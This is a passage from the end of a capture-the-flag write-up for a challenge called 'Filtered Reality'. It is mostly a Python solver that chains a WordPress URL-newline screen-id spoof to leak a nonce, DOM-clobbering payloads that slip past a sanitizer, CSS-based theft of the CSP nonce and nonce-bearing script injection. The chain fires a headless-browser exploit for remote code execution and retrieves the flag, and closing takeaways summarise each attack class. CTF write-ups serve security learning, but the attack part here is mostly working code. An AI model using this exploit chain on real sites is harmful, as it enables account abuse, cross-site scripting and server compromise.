CLERK_USER = 'archive_clerk'
CLERK_PASS = 'ArchiveClerk!2026'
# Spoof $current_screen->id to the Reviewer Desk past a %0A (raw newline) PATH_INFO break, so the
# admin_enqueue_scripts seal handler fires for a mere subscriber and leaks the seal nonce.
SEAL_SCREEN_PATH = '/wp-admin/index.php/x%0A/wp-admin/toplevel_page_archive-desk'


class Clerk:
    """Subscriber session: leaks the reviewer's seal (Stututu screen-id spoof) and uses the
    nonce-only admin-ajax `archive_seal_record` to queue records for the Archivist to render."""

    def __init__(self, base):
        self.base = base
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.seal = ''

    def _open(self, path, data=None):
        req = urllib.request.Request(self.base + path, data=data)
        with self.opener.open(req, timeout=20) as r:
            return r.read().decode('utf-8', 'replace')

    def login(self):
        self._open('/wp-login.php')  # prime wordpress_test_cookie
        body = urllib.parse.urlencode({
            'log': CLERK_USER, 'pwd': CLERK_PASS, 'wp-submit': 'Log In',
            'redirect_to': self.base + '/wp-admin/', 'testcookie': '1'}).encode()
        self._open('/wp-login.php', body)

    def leak_seal(self):
        html = self._open(SEAL_SCREEN_PATH)
        m = re.search(r'id="seal" value="([a-z0-9]+)"', html)
        self.seal = m.group(1) if m else ''
        return self.seal

    def seal_record(self, ref):
        body = urllib.parse.urlencode({
            'action': 'archive_seal_record', '_wpnonce': self.seal, 'ref': ref}).encode()
        try:
            self._open('/wp-admin/admin-ajax.php', body)
        except Exception:
            pass


def clob(inner):
    """DOM-clobbering wrapper: shadow `childNodes` so the sanitizer skips `inner`."""
    return ('<form><input name="childNodes"><input name="childNodes">' + inner + '</form>')


def fallback_for(ref):
    return SXG_FALLBACK + '&ref=' + ref


def solve(host, port):
    base = f'http://{host}:{port}'
    # Per-run token: unique refs + a private leak/flag file so concurrent teams never collide.
    token = 'fr' + base64.b16encode(os.urandom(4)).decode().lower()
    r_css, r_exp, r_leak, r_go = token + 'c', token + 'e', token + 'l', token + 'g'

    blob = base64.b64encode(build_blob(chain_for(RCE_PHP))).decode()
    exploit = EXPLOIT_JS.replace('__BLOB__', blob).replace('__TK__', token)

    # --- Link 0: subscriber foothold -> leak the reviewer's seal (Stututu screen spoof) ---
    clerk = Clerk(base)
    clerk.login()
    if not clerk.leak_seal():
        print('[!] failed to leak the reviewer seal (Link 0)')
        return None
    print(f'[+] reviewer seal: {clerk.seal}')

    print(f'[*] hosting payloads (run token {token})')
    http_get(base + '/?archive_leak=reset&tk=' + token)
    http_post(base, {'archive_submit': '1', 'ref': r_css, 'title': 'c', 'body': trigram_css(token), 'source': ''})
    http_post(base, {'archive_submit': '1', 'ref': r_exp, 'title': 'e', 'body': exploit, 'source': ''})

    # --- Phase 1: file the leak record and report it, then recover the nonce ---
    http_post(base, {'archive_submit': '1', 'ref': r_leak, 'title': 'l', 'body': sxg_body(fallback_for(r_leak)),
              'source': clob("<style>@import url('/?archive_raw=" + r_css + "&fmt=css')</style>")})
    clerk.seal_record(r_leak)

    print('[*] waiting for the Archivist to render the leak record + the CSS to leak the nonce...')
    S, E, M = set(), set(), set()
    candidates = []
    prev_m, stable = -1, 0
    deadline = time.time() + 200
    while time.time() < deadline:
        time.sleep(5)
        try:
            log = http_get(base + '/wp-content/uploads/leak_' + token + '.log')
        except Exception:
            log = ''
        for q in log.splitlines():
            d = urllib.parse.parse_qs(q)
            S |= set(d.get('S', []))
            E |= set(d.get('E', []))
            M |= set(d.get('M', []))
        print(f'    leak: S={len(S)} E={len(E)} M={len(M)}')
        if S and E and len(M) >= 18:
            # Wait for the trigram set to settle, then keep every reconstruction (the leak can be
            # ambiguous when a digram repeats), and inject all candidates.
            stable = stable + 1 if len(M) == prev_m else 0
            prev_m = len(M)
            if stable >= 2:
                candidates = reconstruct(S, E, M)
                if candidates:
                    break
    if not candidates:
        candidates = reconstruct(S, E, M)
    if not candidates:
        print('[!] failed to recover the CSP nonce')
        return None
    print(f'[+] CSP nonce candidate(s): {candidates[:8]}')

    # --- Phase 2: file an inject record per candidate; only the correct nonce's script runs ---
    flagfile = base + '/wp-content/uploads/' + token + 'flag.log'
    for i, cand in enumerate(candidates[:8]):
        rg = r_go + str(i)
        http_post(base, {'archive_submit': '1', 'ref': rg, 'title': 'g', 'body': sxg_body(fallback_for(rg)),
                  'source': clob(f'<iframe srcdoc="<script nonce={cand} src=/?archive_raw={r_exp}></script>"></iframe>')})
        clerk.seal_record(rg)

    print(f'[*] injected {min(len(candidates), 8)} candidate(s); waiting for the Archivist to fire the exploit...')
    deadline = time.time() + 200
    while time.time() < deadline:
        try:
            out = http_get(flagfile)
            if 'HTB{' in out:
                return out.strip()
        except Exception:
            pass
        time.sleep(5)
        print('    ...waiting for the flag')
    return None


def main():
    ap = argparse.ArgumentParser(description='Filtered Reality solver')
    ap.add_argument('--host', default='127.0.0.1')
    ap.add_argument('--port', type=int, default=4000)
    ap.add_argument('--debug', action='store_true')
    args = ap.parse_args()

    try:
        flag = solve(args.host, args.port)
    except Exception as e:
        print(f'[!] error: {e}')
        sys.exit(1)

    if flag:
        print(f'\n[+] Flag: {flag}')
        sys.exit(0)
    print('\n[!] no flag recovered')
    sys.exit(1)


if __name__ == '__main__':
    main()
```

My final methodology closely aligned with the approach discussed in the Discord channel. I highly recommend reading through those logs; it's an absolute goldmine of alternative exploitation paths.

Firing the finalized exploit chain successfully popped the shell and dumped the flag.

![trimuph GIF](https://media.giphy.com/media/v1.Y2lkPTc5MGI3NjExb2l0MzR3M3BieWFrM3EwZzRldmZrcGZrbjVmenk4b3djbTZheXo4bSZlcD12MV9naWZzX3NlYXJjaCZjdD1n/t8pyZiiSnqzrRUAjgU/giphy.gif)


## 5. Key Takeaways

* **Routing Desyncs are Lethal:** Never assume your web server and backend application parse URLs the exact same way. Apache passing URL-decoded newlines (`%0A`) to WordPress's regex engine completely broke the privilege model for page routing.
* **Obscure Web Standards are an Attack Surface:** A strict CSP looks great on paper, but missing directives like `Maps-to` leave the door open for edge-case bypasses, in this case, abusing the automated fallback behavior of Signed HTTP Exchanges (SXG).
* **Update Your Headless Browsers:** Running outdated Chromium versions in Puppeteer bots, especially with `--no-sandbox`, is basically handing out shells. The V8 WASM type confusion bug perfectly highlighted how failing to account for combined type counts (recursive + standalone) breaks memory safety.
* **Use HMAC, Not Custom Hashes:** Relying on simple concatenations like `hash(SECRET + message)` for message authentication is a textbook cryptographic failure. If an attacker knows the hash and the message length, a length extension attack will trivially bypass your filters every time.

## 6. References

* [Wikipedia: Length extension attack](https://en.wikipedia.org/wiki/Length_extension_attack)
* [Pwn.college: V8 Exploitation](https://pwn.college/quarterly-quiz/v8-exploitation/)
* [Bordergate: Linux x64 Reverse Shellcode](https://www.bordergate.co.uk/linux-x64-reverse-shellcode/)
* [Chromium Issue #381696874 (WASM Type Confusion)](https://issues.chromium.org/issues/381696874)
* [Nginx 101: SXG Fallback Host Directive](https://nginx101.com/directives/sxg_fallback_host/)
